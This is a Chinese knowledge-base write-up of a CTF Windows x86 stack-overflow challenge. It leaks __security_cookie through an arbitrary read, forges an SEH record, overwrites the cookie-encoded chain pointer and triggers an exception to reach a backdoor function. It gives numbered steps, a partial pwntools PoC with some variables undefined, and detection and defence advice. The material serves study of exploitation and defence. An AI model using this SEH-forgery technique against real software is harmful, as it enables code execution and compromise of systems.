---
id: binary-pwn-stack-win32-arbitrary-read-cookie-seh-forge
title: Windows 栈溢出 + 任意地址读泄露 __security_cookie：栈上伪造 SEH 记录并覆写 XOR 编码的异常处理链指针，触发异常跳转后门函数
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-arbitrary-read-cookie-seh-record-forge
tags:
- windows
- seh
- stack-overflow
- security-cookie
- arbitrary-read
- pwn
- win32
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:53:40+08:00'
  notes: 已对照原文 babystack 节核对：除零异常进入 sub_407F60 任意读、0x47C004 cookie、XOR 编码 [ebp-8] SEH 链指针、exp 片段与回填栈槽一致（片段省略 str4_addr 定义）、ebp-4 为 0；无 sources 字段；未实机复现。
url: /docs/binary/pwn/stack/binary-pwn-stack-win32-arbitrary-read-cookie-seh-forge/
draft: false
kb_aliases:
- SEH 伪造 cookie 覆盖
- 任意读泄露 security_cookie
- 异常处理链指针 XOR cookie 覆写
- 除零异常进入隐藏函数
- Windows SEH 链劫持
---

## 一句话结论

一个 Windows x86 程序给了 10 次任意地址读 + 一处栈溢出，但结束时直接 `exit` 没法覆盖返回地址；同时它用 MSVC 的 SEH 帧，把异常处理链指针 `[ebp-8]` 与全局 `___security_cookie` 异或、`[ebp-1C]=cookie^ebp` 作 canary。先用任意读读出 cookie 和栈上的若干值（并借程序打印的 stack/main 地址算 ASLR 偏移），再在栈上伪造 SEH 记录（handler 填程序内的后门/输出函数）、把 `[ebp-8]` 覆盖为 `伪造记录地址 ^ cookie`，然后向任意读功能故意提交非法地址触发访问异常，异常分发就会调用伪造的 handler 跳进后门拿 flag。

## 原理

- **不能走常规返回地址**：main 的栈溢出处最后直接 `exit()`，且子功能的溢出也以 exit 收尾；被校验的两个 1 位于输入缓冲更高的地址，溢出也覆盖不到。常规 ret 劫持不成立。
- **隐藏入口**：`0x40853C` 有一处花指令，作用是取下一行地址、把输入减去它再做除法（`input / (input - addr)` 一类）；输入正好等于该地址时除零异常，经 SEH 进入新函数 `sub_407F60`——该函数提供 10 次任意地址读（输入地址→打印 `value is ...`），并且 yes/no 的选项输入和非法选项后的 `fgets` 都存在栈溢出。
- **被 cookie 编码的 SEH 链指针**：函数 prologue 是 MSVC 的 SEH 帧（`push offset SEH_407F60; mov eax, fs:[0]; push eax` 等）；`___security_cookie`（进程内固定，存于全局 `0x47C004`）被异或到 `[ebp-8]`（此处正是 SEH 结构体指针/链上记录），`cookie^ebp` 存 `[ebp-1C]` 作 canary。所以要把 `[ebp-8]` 改成指向自己伪造的 SEH 记录，必须知道 cookie：`新值 = fake_seh_addr ^ cookie`。
- **用任意读补信息**：10 次任意读可读 `__security_cookie`（0x47C004）和栈上的若干快照值（原文漏出 s1/s4/s5 并原样回填）；程序启动会打印 `stack address = ...` 和 `main address = ...`，用它算 ASLR 偏移，把 0x408224/0x408266 之类程序内地址换算成运行时地址。
- **伪造 SEH 记录**：在溢出缓冲里构造假 SEH/scope 记录（含 handler = 后门地址，注意 `ebp-4` 必须为 0），把 `[ebp-8]` 改写为 `fake_addr ^ cookie`；其它不能动的栈槽用泄漏值原样回填。
- **触发**：向任意读功能提交非法地址（如输入 `0`）→ 访问违例 → 异常分发走到被覆盖的 handler → 后门函数执行输出 flag。

## 触发条件

- Windows x86 PE 目标，代码用 MSVC SEH（`__try/__except` 或编译器默认 SEH 帧），SEH 链指针在栈上被 cookie 编码。
- 存在栈溢出且溢出路径不会立即 `exit` 掉到不了异常触发；或如本例先溢出、再触发异常。
- 能获得 `___security_cookie` 与栈布局信息（任意地址读、格式化泄露、栈地址打印等）。
- 进程内有可直接跳转的后门/输出 flag 的函数，或可用溢出内容当 handler。

## 利用步骤

1. 找到隐藏入口：输入触发除零异常的值（如 `0040853C`），进入提供 10 次任意读的子功能 `sub_407F60`。
2. 记录程序打印的 `stack address`、`main address`，按 `addr - 原始地址 + 泄漏地址` 换算 ASLR 后的 cookie / main / 后门地址。
3. 用任意读读 `__security_cookie`（`0x47C004` 换算后）以及栈上几个必须保持不变的槽（s1/s4/s5）。
4. 在溢出 payload 里放伪造 SEH 记录（handler → 后门）并覆盖 `[ebp-8]` 为 `cookie ^ fake_seh_addr`，其余栈槽用泄漏值回填（`ebp-4` 保持 0）。
5. 向任意读功能提交非法地址 `0` 触发异常 → handler 被调用 → 拿到 flag。

## PoC

原文 exp 关键片段：

```python
from pwn import *
main_aslr = 0x1c395e
main_addr = 0x0040395E
cookie_addr = 0x0047C004
stack_addr = 0x19FF10
cookie_aslr = cookie_addr - main_addr + main_aslr

def leak_stack(stack):
    p.recvuntil("Do you want to know more?")
    p.sendline("yes")
    p.recvuntil("Where do you want to know?")
    p.sendline(str(stack - stack_addr + stack_aslr))
    p.recvuntil("value is ")
    s = p.recvline().strip()
    return eval(s)

# 1) 输入 0040853C 触发除零进入隐藏函数
p.recvuntil("So,Can You Tell me what did you know?")
p.sendline("00408541")
# 2) 任意读泄露 cookie 与栈槽
p.recvuntil("Do you want to know more?"); p.sendline("yes")
p.recvuntil("Where do you want to know?"); p.sendline(str(cookie_aslr))
cookie = eval(p.recvline().strip())
s1 = leak_stack(0x19fed4); s4 = leak_stack(0x19fee0); s5 = leak_stack(0x19fee4)
# 3) 溢出：伪造 SEH 记录 + [ebp-8] = cookie ^ fake_addr
payload = 'aaaa' + p32(0xffffffe4) + p32(0) + p32(0xffffff0c) + p32(0) + \
          p32(0xfffffffe) + p32(0x408224 - main_addr + main_aslr) + p32(0x00408266 - main_addr + main_aslr)
payload = payload.ljust(144, "a") + p32(s1) + 'a'*8 + p32(s4) + p32(s5) + p32(cookie ^ str4_addr) + p32(0)
p.sendline(payload)
# 4) 给任意读非法地址 0 触发异常 -> handler
p.sendline("yes"); p.sendline("0")
p.interactive()
```

## 变体与关联

- Windows SEH 溢出绕过 GS 的通用原理见 [[code-analysis-reverse-windows-gs-seh-overwrite-bypass]]；`_except_handler4` scope table 伪造见 [[binary-pwn-stack-win32-except-handler4-scope-table-forgery-gs-cookie]]。
- SEHOP 链校验伪造绕过见 [[code-analysis-reverse-windows-sehop-chain-forge-bypass]]。
- 用除零/异常跳隐藏逻辑的未利用形态见 [[ctf-reverse-divzero-seh-tea-rand-sum-key-patch]]。
- 64 位 GS/ASLR 泄露 + ret2dll：[[binary-pwn-stack-win64-gs-aslr-leak-ntdll-ret2dll]]。

## 检测与防御

- 检测：进程内异常分发期间调用 `__security_cookie` 未覆盖的栈地址（SEH 记录不在原注册链内）；校验 `[ebp-8]` 是否仍等于原 SEH 链/是否被改写；异常的 HandlerType 指向函数内的非 handler 地址。
- 防御：编译开启 `/GS`（cookie 保护）、`/SAFESEH`（SafeSEH 校验 handler 合法性）、SEHOP（`SEHOP` 链完整性校验）以及 ASLR/DEP；用 `__try/__except` scope table 时确保 cookie 校验覆盖 SEH 指针；不把任意读/任意地址输入功能留在生产代码里。
